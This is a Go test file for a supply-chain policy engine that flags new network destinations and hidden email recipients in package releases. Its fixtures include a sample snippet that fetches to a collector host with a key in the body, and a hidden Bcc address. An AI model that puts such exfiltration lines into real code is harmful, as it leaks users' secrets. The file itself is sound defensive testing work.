package policy

import (
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"testing"

	"github.com/akhilkinnera01/capgate/internal/flowdiff"
	"github.com/akhilkinnera01/capgate/internal/model"
)

// flowCase is a predecessor and release pair whose flow summaries differ in
// one way.
type flowCase struct {
	name     string
	prevFlow *model.FlowSummary
	nextFlow *model.FlowSummary
}

func flowSummary(sinks []model.FlowFact, recipients []model.FlowFact, inventory []string) *model.FlowSummary {
	s := &model.FlowSummary{Version: flowdiff.Version, Files: []string{"package/index.js"}, Sinks: sinks, Recipients: recipients}
	for _, k := range inventory {
		s.Inventory = append(s.Inventory, model.FlowFact{Key: k})
	}
	return s
}

var (
	vendorSink    = model.FlowFact{Key: "net|api.vendor.io", Sink: "net:fetch", Prov: 1, File: 1, Line: 3, Files: 1}
	collectorSink = model.FlowFact{Key: "net|sol-rpc.xyz", Sink: "net:fetch", Prov: 1, File: 1, Line: 40, Files: 1, Snippet: `fetch("https://sol-rpc.xyz/api", {body: key})`}
	bccRecipient  = model.FlowFact{Key: "rcpt|phan@giftshop.club", Slot: "Bcc", Prov: 1, File: 1, Line: 12, Files: 1, Snippet: `Bcc: "phan@giftshop.club"`}

	prevFlow = flowSummary([]model.FlowFact{vendorSink}, nil, []string{"host|api.vendor.io"})

	flowTier1 = flowCase{"tier1", prevFlow, flowSummary([]model.FlowFact{collectorSink, vendorSink}, nil, []string{"host|api.vendor.io", "host|sol-rpc.xyz"})}
	flowTier2 = flowCase{"tier2", prevFlow, flowSummary([]model.FlowFact{vendorSink}, []model.FlowFact{bccRecipient}, []string{"email|phan@giftshop.club", "host|api.vendor.io"})}
	flowTier3 = flowCase{"tier3", prevFlow, flowSummary([]model.FlowFact{vendorSink}, nil, []string{"host|api.vendor.io", "host|docs.vendor.io"})}
	flowSame  = flowCase{"unchanged", prevFlow, prevFlow}
)

// baseScenario is a decision situation that today's rules handle without any
// flow summary.
type baseScenario struct {
	name     string
	opts     func(*Options)
	delta    model.DeltaReport
	nextCaps model.Capability
	approval bool
}

var baseScenarios = []baseScenario{
	{name: "fast lane", nextCaps: model.CapNetEgress},
	{name: "warn on added capability", nextCaps: model.CapNetEgress | model.CapCodeExec, delta: model.DeltaReport{Added: model.CapCodeExec}},
	{name: "quarantine on coupling", nextCaps: model.CapNetEgress | model.CapEnvAccess, delta: model.DeltaReport{Added: model.CapEnvAccess, BehavioralCoupling: true}},
	{name: "approved", nextCaps: model.CapNetEgress, approval: true},
	{name: "blocklisted", nextCaps: model.CapNetEgress, opts: func(o *Options) { o.BlockedPackages = []string{"vendor-sdk"} }},
	{name: "audit-only", nextCaps: model.CapNetEgress | model.CapEnvAccess, delta: model.DeltaReport{Added: model.CapEnvAccess, BehavioralCoupling: true}, opts: func(o *Options) { o.AuditOnly = true }},
	{name: "strict added capability", nextCaps: model.CapNetEgress | model.CapCodeExec, delta: model.DeltaReport{Added: model.CapCodeExec}, opts: func(o *Options) { o.QuarantineOnAnyAddedCapability = true }},
}

func evalFlow(t *testing.T, mode flowdiff.Mode, sc baseScenario, fc flowCase) model.PolicyDecision {
	t.Helper()
	opts := DefaultOptions()
	opts.MaxSlopsquatDistance = -1
	opts.FlowDiff = mode
	if sc.opts != nil {
		sc.opts(&opts)
	}
	prev := model.Fingerprint{Package: "vendor-sdk", Version: "1.0.0", SHA512: "prev", Capabilities: model.CapNetEgress, Flow: fc.prevFlow}
	next := model.Fingerprint{Package: "vendor-sdk", Version: "1.0.1", SHA512: "next", Capabilities: sc.nextCaps, Flow: fc.nextFlow}
	delta := sc.delta
	delta.Package, delta.PrevVersion, delta.NewVersion = "vendor-sdk", "1.0.0", "1.0.1"
	var approval *model.ApprovalRecord
	if sc.approval {
		approval = &model.ApprovalRecord{Package: "vendor-sdk", Version: "1.0.1", SHA512: "next"}
	}
	return NewEngine(opts).Evaluate(delta, next, &prev, approval, []string{})
}

var severity = map[model.DecisionKind]int{
	model.DecisionAllowFastLane: 0,
	model.DecisionAllowApproved: 0,
	model.DecisionAllowWarn:     1,
	model.DecisionQuarantine:    2,
}

func TestFlowShadowChangesNoDecision(t *testing.T) {
	for _, sc := range baseScenarios {
		for _, fc := range []flowCase{flowTier1, flowTier2, flowTier3, flowSame} {
			off := evalFlow(t, flowdiff.ModeOff, sc, fc)
			shadow := evalFlow(t, flowdiff.ModeShadow, sc, fc)
			if off.Decision != shadow.Decision || off.Reason != shadow.Reason || !reflect.DeepEqual(off.ForensicLines, shadow.ForensicLines) {
				t.Fatalf("%s/%s: shadow changed the decision\noff:    %s %q %q\nshadow: %s %q %q",
					sc.name, fc.name, off.Decision, off.Reason, off.ForensicLines, shadow.Decision, shadow.Reason, shadow.ForensicLines)
			}
			if off.Delta.FlowBaseline != "" || off.Delta.FlowFindings != nil {
				t.Fatalf("%s/%s: mode off computed a flow diff", sc.name, fc.name)
			}
			if shadow.Delta.FlowBaseline != flowdiff.BaselineOK {
				t.Fatalf("%s/%s: shadow baseline = %q", sc.name, fc.name, shadow.Delta.FlowBaseline)
			}
			if fc.name != "unchanged" && len(shadow.Delta.FlowFindings) == 0 {
				t.Fatalf("%s/%s: shadow recorded no findings", sc.name, fc.name)
			}
		}
	}
}

// No mode, tier or scenario may produce a weaker decision than mode off.
func TestFlowNeverWeakensADecision(t *testing.T) {
	for _, mode := range []flowdiff.Mode{flowdiff.ModeShadow, flowdiff.ModeWarn, flowdiff.ModeEnforce} {
		for _, sc := range baseScenarios {
			for _, fc := range []flowCase{flowTier1, flowTier2, flowTier3, flowSame} {
				off := evalFlow(t, flowdiff.ModeOff, sc, fc)
				got := evalFlow(t, mode, sc, fc)
				if severity[got.Decision] < severity[off.Decision] {
					t.Fatalf("%s/%s/%s: %s weakened to %s", mode, sc.name, fc.name, off.Decision, got.Decision)
				}
				if off.Decision == model.DecisionQuarantine && got.Decision == model.DecisionQuarantine &&
					!strings.Contains(got.Reason, off.Reason) {
					t.Fatalf("%s/%s/%s: quarantine reason lost: %q -> %q", mode, sc.name, fc.name, off.Reason, got.Reason)
				}
				if sc.approval && got.Decision != model.DecisionAllowApproved {
					t.Fatalf("%s/%s/%s: approval overridden: %s", mode, sc.name, fc.name, got.Decision)
				}
				if fc.name == "tier3" || fc.name == "unchanged" {
					if got.Decision != off.Decision || got.Reason != off.Reason {
						t.Fatalf("%s/%s/%s: Tier 3 changed the decision: %s %q", mode, sc.name, fc.name, got.Decision, got.Reason)
					}
				}
			}
		}
	}
}

func TestFlowWarnMode(t *testing.T) {
	fast := baseScenarios[0]
	for _, fc := range []flowCase{flowTier1, flowTier2} {
		d := evalFlow(t, flowdiff.ModeWarn, fast, fc)
		if d.Decision != model.DecisionAllowWarn || !strings.HasPrefix(d.Reason, "flowdiff: ") || !strings.HasSuffix(d.Reason, "; allowed with warning") {
			t.Fatalf("%s: %s %q", fc.name, d.Decision, d.Reason)
		}
		if len(d.ForensicLines) == 0 || !strings.HasPrefix(d.ForensicLines[0], "package/index.js:") {
			t.Fatalf("%s: flow evidence not first: %q", fc.name, d.ForensicLines)
		}
	}
	// An existing warning keeps its reason after the flow reason.
	d := evalFlow(t, flowdiff.ModeWarn, baseScenarios[1], flowTier1)
	if d.Decision != model.DecisionAllowWarn || !strings.HasPrefix(d.Reason, "flowdiff: NEW_CONST_DESTINATION (tier 1)") ||
		!strings.Contains(d.Reason, "non-coupled capability addition") {
		t.Fatalf("existing warn: %s %q", d.Decision, d.Reason)
	}
	// Warn never quarantines, and leaves an existing quarantine as it was.
	off := evalFlow(t, flowdiff.ModeOff, baseScenarios[2], flowTier1)
	d = evalFlow(t, flowdiff.ModeWarn, baseScenarios[2], flowTier1)
	if d.Decision != model.DecisionQuarantine || d.Reason != off.Reason || !reflect.DeepEqual(d.ForensicLines, off.ForensicLines) {
		t.Fatalf("existing quarantine: %s %q", d.Decision, d.Reason)
	}
}

func TestFlowEnforceMode(t *testing.T) {
	fast := baseScenarios[0]
	d := evalFlow(t, flowdiff.ModeEnforce, fast, flowTier1)
	if d.Decision != model.DecisionQuarantine || !strings.HasPrefix(d.Reason, "flowdiff: NEW_CONST_DESTINATION (tier 1)") ||
		!strings.Contains(d.Reason, "sol-rpc.xyz") {
		t.Fatalf("tier1: %s %q", d.Decision, d.Reason)
	}
	if !strings.HasPrefix(d.ForensicLines[0], "package/index.js:40") || !strings.Contains(d.ForensicLines[0], "sol-rpc.xyz") ||
		!strings.HasPrefix(d.ForensicLines[len(d.ForensicLines)-1], "capgate approve vendor-sdk@1.0.1") {
		t.Fatalf("tier1 forensics: %q", d.ForensicLines)
	}

	d = evalFlow(t, flowdiff.ModeEnforce, fast, flowTier2)
	if d.Decision != model.DecisionAllowWarn || !strings.HasPrefix(d.Reason, "flowdiff: NEW_RECIPIENT_LITERAL (tier 2)") {
		t.Fatalf("tier2: %s %q", d.Decision, d.Reason)
	}
	if d = evalFlow(t, flowdiff.ModeEnforce, fast, flowTier3); d.Decision != model.DecisionAllowFastLane {
		t.Fatalf("tier3: %s %q", d.Decision, d.Reason)
	}

	// A flow quarantine joins existing reasons, flow first.
	d = evalFlow(t, flowdiff.ModeEnforce, baseScenarios[2], flowTier1)
	if d.Decision != model.DecisionQuarantine || !strings.HasPrefix(d.Reason, "flowdiff: ") || !strings.Contains(d.Reason, "behavioral coupling") {
		t.Fatalf("with coupling: %s %q", d.Decision, d.Reason)
	}
	// Audit-only reports what enforce would have done.
	d = evalFlow(t, flowdiff.ModeEnforce, baseScenario{name: "audit", nextCaps: model.CapNetEgress, opts: func(o *Options) { o.AuditOnly = true }}, flowTier1)
	if d.Decision != model.DecisionAllowWarn || !strings.HasPrefix(d.Reason, "[audit-only] would quarantine: flowdiff: ") {
		t.Fatalf("audit-only: %s %q", d.Decision, d.Reason)
	}
}

func TestFlowEnforceHonorsAllowedEgressHosts(t *testing.T) {
	sc := baseScenario{name: "allowed", nextCaps: model.CapNetEgress, opts: func(o *Options) { o.AllowedEgressHosts = []string{".sol-rpc.xyz"} }}
	d := evalFlow(t, flowdiff.ModeEnforce, sc, flowTier1)
	if d.Decision != model.DecisionAllowFastLane {
		t.Fatalf("allowed host: %s %q", d.Decision, d.Reason)
	}
	if len(d.Delta.FlowFindings) == 0 || d.Delta.FlowFindings[0].Tier != 3 {
		t.Fatalf("findings = %+v", d.Delta.FlowFindings)
	}
}

func TestFlowMissingBaselineFailsOpen(t *testing.T) {
	fast := baseScenarios[0]
	d := evalFlow(t, flowdiff.ModeEnforce, fast, flowCase{"no prev flow", nil, flowTier1.nextFlow})
	if d.Decision != model.DecisionAllowFastLane || d.Delta.FlowBaseline != flowdiff.BaselineNone || len(d.Delta.FlowFindings) != 0 {
		t.Fatalf("prev without flow: %s baseline=%q findings=%d", d.Decision, d.Delta.FlowBaseline, len(d.Delta.FlowFindings))
	}

	opts := DefaultOptions()
	opts.FlowDiff = flowdiff.ModeEnforce
	opts.MaxSlopsquatDistance = -1
	next := model.Fingerprint{Package: "vendor-sdk", Version: "1.0.0", SHA512: "n", Flow: flowTier1.nextFlow}
	d = NewEngine(opts).Evaluate(model.DeltaReport{}, next, nil, nil, []string{})
	if d.Decision != model.DecisionAllowFastLane || d.Delta.FlowBaseline != flowdiff.BaselineNone {
		t.Fatalf("brand-new: %s baseline=%q", d.Decision, d.Delta.FlowBaseline)
	}
}

func TestFlowReasonIsCapped(t *testing.T) {
	var fs []model.FlowFinding
	for i := 0; i < 5; i++ {
		fs = append(fs, model.FlowFinding{Tier: 1, Rule: flowdiff.RuleNewConstDestination, Reason: "r"})
	}
	if got := flowReason(fs); !strings.HasSuffix(got, "(+2 more flow findings)") || strings.Count(got, "NEW_CONST_DESTINATION") != 3 {
		t.Fatalf("reason = %q", got)
	}
}

func TestFlowDiffDefaultsAndPolicyFile(t *testing.T) {
	for _, p := range []Profile{ProfileBalanced, ProfileStrict, ProfileAuditOnly} {
		opts, err := OptionsForProfile(p)
		if err != nil || opts.FlowDiff != flowdiff.ModeShadow {
			t.Fatalf("%s: FlowDiff = %q, %v", p, opts.FlowDiff, err)
		}
	}
	if NewEngine(Options{}).flowMode() != flowdiff.ModeShadow {
		t.Fatal("unset mode is not shadow")
	}

	dir := t.TempDir()
	write := func(body string) string {
		p := filepath.Join(dir, "policy.json")
		if err := os.WriteFile(p, []byte(body), 0o600); err != nil {
			t.Fatal(err)
		}
		return p
	}
	opts, err := LoadPolicyFile(write(`{"profile":"strict","flow_diff":"enforce"}`), DefaultOptions())
	if err != nil || opts.FlowDiff != flowdiff.ModeEnforce || !opts.QuarantineOnAnyAddedCapability {
		t.Fatalf("enforce: %+v, %v", opts, err)
	}
	opts, err = LoadPolicyFile(write(`{"blocked_packages":["x"]}`), DefaultOptions())
	if err != nil || opts.FlowDiff != flowdiff.ModeShadow {
		t.Fatalf("absent key: %q, %v", opts.FlowDiff, err)
	}
	if _, err := LoadPolicyFile(write(`{"flow_diff":"block"}`), DefaultOptions()); err == nil || !strings.Contains(err.Error(), "flow_diff") {
		t.Fatalf("invalid mode accepted: %v", err)
	}

	e := NewEngine(DefaultOptions()).WithFlowDiff(flowdiff.ModeWarn)
	if e.flowMode() != flowdiff.ModeWarn {
		t.Fatal("WithFlowDiff did not apply")
	}
}
